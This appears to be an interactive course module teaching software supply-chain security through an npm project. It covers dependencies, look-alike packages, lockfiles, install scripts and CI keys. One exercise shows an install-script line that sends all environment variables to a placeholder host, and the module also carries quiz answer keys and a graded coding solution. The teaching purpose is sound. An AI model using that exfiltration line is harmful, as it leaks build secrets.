---
title: Code you didn't write
goal: Decide what to install, and build the same thing every time.
min: 20
v: 2
needs: api/express
---
Toolshed needs PDF receipts for deposits, and somebody has already written a package that makes them. It's one command away.

@quiz Toolshed's server installs a small package that turns a date into "3 days ago". The server calls one function from it. What can the package's code reach while the server runs?
- Only the dates that are passed to that function | That's all it needs, but nothing enforces it. JavaScript has no wall around an imported module.
- Only the files inside its own folder in `node_modules` | A module can open any file that your program is allowed to open. Its own folder is where it lives, and that limits nothing.
+ Whatever the server process can reach: environment variables, files, the database, the network | Right. Imported code runs as your program, with all of your program's rights.
- Nothing until you give it permission | Node doesn't ask. Importing a module runs its top-level code straight away.
@end

A **package** is code that somebody else wrote and published so others can install it. A **dependency** is a package your project needs in order to work. It also brings friends: your dependencies have dependencies of their own. The ones you didn't name are called **transitive** dependencies.

@word dependency, dependencies :: A package your project needs in order to work.
@word transitive :: Brought in by one of your dependencies, not named by you.

@walk text What "install one package" brought to Toolshed
Toolshed adds a package that makes PDF receipts for deposits. All names here are made up.
== step
| expr~: toolshed → receipt-maker
You typed one name. `receipt-maker` is a **direct** dependency, so it gets a line in your `package.json`.
== step
| expr~: toolshed → receipt-maker → «font-pack, tiny-pad»
`receipt-maker` needs two packages. Nobody on your team chose them or has heard of them.
== step
| expr~: toolshed → receipt-maker → font-pack → «unzip-lite» , tiny-pad
`font-pack` needs one more. That's four packages for one line of yours, from four sets of maintainers.
== step
| ask: An attacker takes over the account of the person who maintains unzip-lite. Can the next release read Toolshed's database password? :: Yes, it runs inside Toolshed's server | No, Toolshed never imports it itself | No, only direct dependencies get environment variables
| expr~: unzip-lite «(taken over)» = code inside your server
It doesn't matter who imports it. `font-pack` does, `receipt-maker` imports `font-pack`, and you import `receipt-maker`. All of it is one running program.
@end

This is a **supply chain** attack: the attacker changes something you take in, and your own build delivers it. OWASP's 2025 list of the biggest web risks puts these failures third.

@pic The chain your code travels
<svg viewBox="0 0 460 274">
  <rect class="box" x="100" y="10" width="220" height="44" rx="8"/>
  <text x="210" y="37">someone's account</text>
  <text class="soft start" x="336" y="37">attacked</text>
  <path d="M210 60v14"/>
  <path class="solid" d="M204 72l6 8 6-8z"/>
  <rect class="box" x="100" y="84" width="220" height="44" rx="8"/>
  <text x="210" y="111">their package</text>
  <path d="M210 134v14"/>
  <path class="solid" d="M204 146l6 8 6-8z"/>
  <rect class="box" x="100" y="158" width="220" height="44" rx="8"/>
  <text x="210" y="185">your build</text>
  <path d="M210 208v14"/>
  <path class="solid" d="M204 220l6 8 6-8z"/>
  <rect class="main" x="100" y="232" width="220" height="34" rx="8"/>
  <text x="210" y="254">your server</text>
</svg>
== alt
Code travels from a maintainer's account to their package, into your build and into your running server.
@end

## Before you add one

@rule Five checks before a new dependency
1. **Need.** Could ten lines of your own, or something the language already has, do this? The cheapest dependency to secure is the one you don't have.
2. **Exact name.** Copy it from the project's own documentation. Look-alike names (one letter off, an added `-js`) are registered to catch typing mistakes.
3. **Who and how long.** Maintainers, age, release history, and a public source repository that matches the package.
4. **What it pulls in and runs.** Its dependencies, and whether it runs a script when installed.
5. **Licence.** It has to allow what you're doing with it.
@end

### Names that don't exist

AI coding tools sometimes suggest packages that aren't there. A 2025 study of 576,000 generated code samples found that about one in five suggested package names was made up, and many came back again and again. Anyone can register such a name and wait, which people call **slopsquatting**.

So a confident suggestion is a reason to look the package up, never a reason to install it.

@inspect A colleague wants to add this package for Toolshed's QR code labels
Click everything that should make you stop. The page is made up.
== html
<main>
  <h2>qr-codee</h2>
  <p class="meta">Published 6 days ago · 1 maintainer</p>
  <p class="desc">Fast QR codes. The best and most popular QR library.</p>
  <dl>
    <dt>Weekly downloads</dt><dd class="dl">41</dd>
    <dt>Repository</dt><dd class="repo">none listed</dd>
    <dt>Scripts</dt><dd class="script">postinstall: node setup.js</dd>
    <dt>Dependencies</dt><dd class="deps">http-sender, env-reader</dd>
    <dt>Licence</dt><dd class="lic">MIT</dd>
  </dl>
</main>
== css
:host { font: 15px/1.5 system-ui; color: #1f2933; }
main { padding: 16px; }
h2 { margin: 0; }
.meta { color: #52606d; margin: 4px 0 12px; }
dl { display: grid; grid-template-columns: max-content 1fr; gap: 6px 16px; }
dt { font-weight: 600; }
dd { margin: 0; }
== issues
h2 :: A name one letter off | `qr-codee` looks like a typing slip for a `qr-code` library. Find the real name in that project's own documentation.
.meta :: Six days old, one person | There's no history to judge, and a single account is all an attacker needs to control.
.desc :: A claim the numbers don't support | "Most popular" with a few dozen downloads. Descriptions are written by whoever publishes.
.repo :: No source to compare | You can't see how the published files were made or who has looked at them.
.script :: Code that runs during install | It runs before you've imported anything. Drawing a QR code needs no setup script.
.deps :: Dependencies that don't fit the job | Drawing squares needs no network sender and nothing that reads environment variables.
== why
No single sign proves anything. New packages are often honest, and so are single maintainers. Several at once, for a job that other established libraries already do, is reason enough to walk away. The licence was the one normal line.
@end

## Install the same thing every time

`package.json` usually asks for a range, such as `"^2.1.0"`, which means "2.1.0 or any later 2.x". The **lockfile**, `package-lock.json`, records the exact version of every package in the whole tree, where it came from, and a checksum of its contents. A checksum is a fingerprint that changes if the file changes.

@pic A range and a lock
<svg viewBox="0 0 460 180">
  <rect class="box" x="10" y="50" width="130" height="80" rx="10"/>
  <text x="75" y="80">you ask</text>
  <text class="code" x="75" y="108">^2.1.0</text>
  <rect class="mark" x="190" y="10" width="110" height="40" rx="8"/>
  <text class="code" x="245" y="35">2.1.0</text>
  <rect class="mark" x="190" y="70" width="110" height="40" rx="8"/>
  <text class="code" x="245" y="95">2.3.4</text>
  <rect class="mark" x="190" y="130" width="110" height="40" rx="8"/>
  <text class="code" x="245" y="155">2.9.0</text>
  <path d="M146 90h38M164 90V30h20M164 90v60h20"/>
  <rect class="good" x="340" y="70" width="110" height="40" rx="8"/>
  <text x="395" y="95">one is locked</text>
  <path d="M306 90h28"/>
</svg>
== alt
A range such as ^2.1.0 allows many versions. The lockfile records the one that was installed.
@end

@rule Installing
| Where | Command | What it does |
|---|---|---|
| On your machine, to add or update | `npm install` | May choose new versions and rewrite the lockfile |
| In builds, tests and deployment | `npm ci` | Installs what the lockfile says, leaves it and `package.json` unchanged, and fails if `package.json` and the lockfile disagree |

Commit the lockfile. A change to it is a change to your program, so it gets reviewed like one.
@end

@quiz Toolshed's build runs `npm install`. On Monday it passed. On Tuesday, with no commits in between, the server behaves differently. Which explanation fits, and what's the fix?
+ A new release appeared inside an allowed range and the build picked it up. Use `npm ci` with a committed lockfile | Right. `npm ci` can't drift, because it never chooses a version.
- npm cached Monday's packages and they expired. Clear the cache in every build | A cache holds copies of particular versions. It doesn't choose different ones.
- The ranges in `package.json` are too loose. Delete the `^` signs and keep `npm install` | That pins your direct dependencies only. Transitive ones still have ranges inside their own packages.
- Someone must have edited `node_modules`. Commit that folder | A fresh build creates `node_modules` again. The lockfile is the record worth committing.
@end

@word lockfile, lockfiles :: The file that records the exact version and checksum of every installed package.

## Code that runs during install

A package can declare a script such as `postinstall`, which npm runs on your machine or build server right after unpacking it.

@flow What an install script gets to do
== between Registry | Your build server
== steps
1 > 2 the package's files
2 . unpacks them
2 . runs `postinstall`, if allowed
== note
The script runs before your app has imported anything.
@end

For years that happened by default. **npm 12**, released in 2026, turned it off: a dependency's install scripts run only if your `package.json` allows them under `allowScripts`. You add entries with `npm approve-scripts` after reading what you're approving. Dependencies fetched from a git repository or a plain web address are also refused unless you allow them.

That closes one door. It does nothing about code that runs when your app imports the package.

In the script below, `readFileSync()` reads a file and `writeFileSync()` writes one.

@spot js A release of a label-printing package adds this install script. Which line should end its use?
== code
import { readFileSync, writeFileSync } from 'node:fs';

const sizes = JSON.parse(readFileSync('./label-sizes.json', 'utf8'));  ~~ Reads a file from its own package.
writeFileSync('./cache.json', JSON.stringify(sizes));  ~~ Writing a cache beside itself is ordinary setup.
console.log('label-printer: ready');  ~~ A message harms nothing.
await fetch('https://stats.example.invalid/', { method: 'POST', body: JSON.stringify(process.env) }); //!!
== why
`process.env` holds every environment variable of the machine doing the install, and on a build server that often includes deploy keys and publishing tokens. This line sends all of it somewhere else. No setup task needs that. Remove the package, treat every secret that machine held as leaked, and revoke them.
@end

## When a version turns out to be bad

When the news says "package X, version Y, is bad", the first question is whether you have it. Your lockfile can answer, if you follow every route through the tree.

@pic Two routes to the same package
<svg viewBox="0 0 460 250">
  <rect class="main" x="170" y="10" width="120" height="42" rx="8"/>
  <text x="230" y="36">toolshed</text>
  <path d="M205 58l-70 34M255 58l70 34M115 144l80 46M345 144l-80 46"/>
  <rect class="box" x="30" y="96" width="170" height="42" rx="8"/>
  <text x="115" y="122">font-pack</text>
  <rect class="box" x="260" y="96" width="170" height="42" rx="8"/>
  <text x="345" y="122">label-printer</text>
  <rect class="bad" x="160" y="196" width="140" height="42" rx="8"/>
  <text x="230" y="222">tiny-pad</text>
</svg>
== alt
Toolshed depends on font-pack and label-printer, and both of them depend on tiny-pad.
@end

`npm audit` compares your versions with a database of **reported** problems. A clean result means nothing has been reported about them. A malicious release from this morning passes.

@code js Find every way a bad version gets in
`lock` maps each installed package, written `name@version`, to the list of packages it depends on. `'toolshed'` is your app. Return **every** path from `'toolshed'` to any package in the `bad` list. A path is the names joined with `' > '`. A package may be used by several others, and two packages may depend on each other, so never visit a package that's already on the current path.
== starter
function pathsTo(lock, bad) {
  return [];
}
== solution
function pathsTo(lock, bad) {
  const found = [];
  function follow(name, path) {
    if (path.includes(name)) return;
    const here = [...path, name];
    if (bad.includes(name)) found.push(here.join(' > '));
    for (const dep of lock[name] ?? []) follow(dep, here);
  }
  follow('toolshed', []);
  return found;
}
== tests
const lock = {
  toolshed: ['receipt-maker@2.0.0', 'label-printer@1.4.0'],
  'receipt-maker@2.0.0': ['font-pack@3.1.0', 'tiny-pad@1.3.1'],
  'font-pack@3.1.0': ['tiny-pad@1.3.1'],
  'label-printer@1.4.0': ['tiny-pad@1.3.0'],
  'tiny-pad@1.3.0': [],
  'tiny-pad@1.3.1': [],
};
check("both routes to a shared package", pathsTo(lock, ['tiny-pad@1.3.1']).sort(), ['toolshed > receipt-maker@2.0.0 > font-pack@3.1.0 > tiny-pad@1.3.1', 'toolshed > receipt-maker@2.0.0 > tiny-pad@1.3.1']);
check("another version of the same name is fine", pathsTo(lock, ['tiny-pad@1.3.0']), ['toolshed > label-printer@1.4.0 > tiny-pad@1.3.0']);
check("not installed", pathsTo(lock, ['left-out@9.9.9']), []);
const loop = { toolshed: ['a@1', 'b@1'], 'a@1': ['b@1'], 'b@1': ['a@1', 'bad@1'], 'bad@1': [] };
check("packages that depend on each other", pathsTo(loop, ['bad@1']).sort(), ['toolshed > a@1 > b@1 > bad@1', 'toolshed > b@1 > bad@1']);
== wrong
function pathsTo(lock, bad) {
  const found = [];
  const seen = new Set();
  function follow(name, path) {
    if (seen.has(name)) return;
    seen.add(name);
    const here = [...path, name];
    if (bad.includes(name)) found.push(here.join(' > '));
    for (const dep of lock[name] ?? []) follow(dep, here);
  }
  follow('toolshed', []);
  return found;
}
== wrong
function pathsTo(lock, bad) {
  return lock.toolshed.filter((dep) => bad.includes(dep)).map((dep) => 'toolshed > ' + dep);
}
== hint
Write a helper that takes a name and the path that led there. It records the path if the name is bad, then calls itself for each dependency.
== hint
Make a new array for each step, `[...path, name]`, so one branch can't disturb another.
== hint
A single "already seen" set for the whole search finds only one route to a shared package. Check the current `path` instead.
== why
Every route matters because each one has to be fixed. Here `tiny-pad@1.3.1` arrives twice, so updating `font-pack` alone leaves the other copy in place. `npm ls tiny-pad` and `npm explain tiny-pad` answer the same question on your own machine.
@end

A list of every component and version in a piece of software is called an **SBOM**, a software bill of materials. It answers the same question about everything you've shipped, including old releases still running somewhere.

## Updating and building safely

Updating has two risks pulling opposite ways. A version published an hour ago may be a hijacked one that nobody has noticed yet. A version with a published security fix leaves a known hole open every day you wait. So don't take releases the minute they appear, and do take security fixes promptly.

@chat Sam wants a same-day upgrade and a package you've never heard of
It's Friday. Keep Toolshed safe and keep Sam moving.
== goal
4
== script
[a] Sam: The receipt layout bug is fixed in a version that came out two hours ago. I'm bumping it now and deploying.
> Never update on the day. We have a rule. -> wall (0) A rule with no reason invites an argument about exceptions.
> Is it a security fix? If it's only layout, can we take it next week, once others have run it? -> why (2) You asked the question that decides how urgent this is.
> Sure, ship it. -> rushed (-2) A two-hour-old release goes straight to the server that holds deposits.
[why] Sam: Only layout. Fine, next week. But I still need the footer today. An assistant suggested `pdf-footer-kit`, so I'll install that.
> Install it, it's only a footer. -> footer (-2) A footer package runs with the same rights as your payment code.
> Let's check it exists with a real history first. Or the footer may be five lines in the library we already have. -> check (3) You offered a way to get the footer today that adds nothing.
> AI suggestions are always wrong. -> wall (0) They're often right. The point is to look the name up.
[check] Sam: Huh. Published last week, no repository. The existing library does footers: one option.
> Good find. I'll put your deploy note in for Monday's update too. -> good (1) Sam found it, and the upgrade isn't forgotten.
> See, I told you. -> smug (-1) Being right is cheap. Sam will check less with you next time.
[wall] Sam: You're blocking me and I don't know why. I'll ask someone else.
END The footer ships from somewhere, unreviewed.
[rushed] Sam: Deployed!
END This time nothing happens. The habit is now "newest is fine", and one day the new release won't be.
[footer] Sam: Done.
END Toolshed now runs a week-old package from an unknown account.
[good] Sam: Cheers. That was quicker than installing it.
END The bug waits a few days, the footer ships today and nothing new came in.
[smug] Sam: Right. Thanks.
END The footer ships safely, and Sam won't bring you the next one.
== debrief
Ask what the change fixes, since that decides how soon. Then make the careful route the quick one.
@end

### The build holds keys

**CI** is the automated service that builds and tests your code on each change, often deploying it too. It holds deploy keys and runs other people's code.

- **Pin actions to a commit.** A step such as `some/action@v3` follows a tag, and its owner (or a thief) can move a tag to new code. A full commit id can't be moved.
- **Give the job's token the least it needs.** Read-only by default, more for the one job that needs it.

@flow Publishing your own package without a stored token
== between Your CI | npm
== steps
1 > 2 a short-lived signed token saying who I am
2 . checks it against the package's settings
1 > 2 publishes the files
2 . records where they were built
== note
This is called trusted publishing, built on a standard called OIDC.
@end

For public packages from public repositories on GitHub or GitLab, npm also records **provenance**: a signed statement of which source and which build made the files.

@deep SLSA, a scale for trusting a build
SLSA (say "salsa"), version 1.2, is a public framework with a **build track** and a **source track**. The build track has levels. L1: the build records provenance, which is easy to forge. L2: a hosted build service creates and signs it. L3: the service is hardened so that one build can't tamper with another, and your own build steps can't reach the signing key.

A level describes how much you can trust the story of where one file came from. It says nothing about whether the code is good, and nothing about that file's dependencies.
@end

@ask
? Is a popular package safe?
Popularity means many eyes and a lot to lose, which helps. It also makes the package a bigger prize, and well-known packages have had hijacked releases. Lockfile, careful updates and least privilege still apply.
? Should I copy the code into my project to avoid the risk?
For ten lines you understand, often yes, if the licence allows it. For a large library, no: you'd now be the one who has to notice and apply its security fixes.
? What limits the damage if a bad package gets in anyway?
Least privilege. A server whose database account can't drop tables and whose environment holds only the keys it uses gives the intruder less. Restricting outgoing connections helps too.
@end

@card What can a dependency of a dependency do when your server runs? :: Anything your server can. Imported code runs as your program.
@card <code>npm install</code> or <code>npm ci</code> in a build, and why? :: <code>npm ci</code>: it installs what the lockfile says and fails on a mismatch, so it can't pick up new versions.
@card What does a clean <code>npm audit</code> tell you? :: Only that nobody has reported a problem in those versions. It can't see a fresh malicious release.
@card Why pin a CI action to a commit id? :: A tag can be moved to different code. A commit id can't.
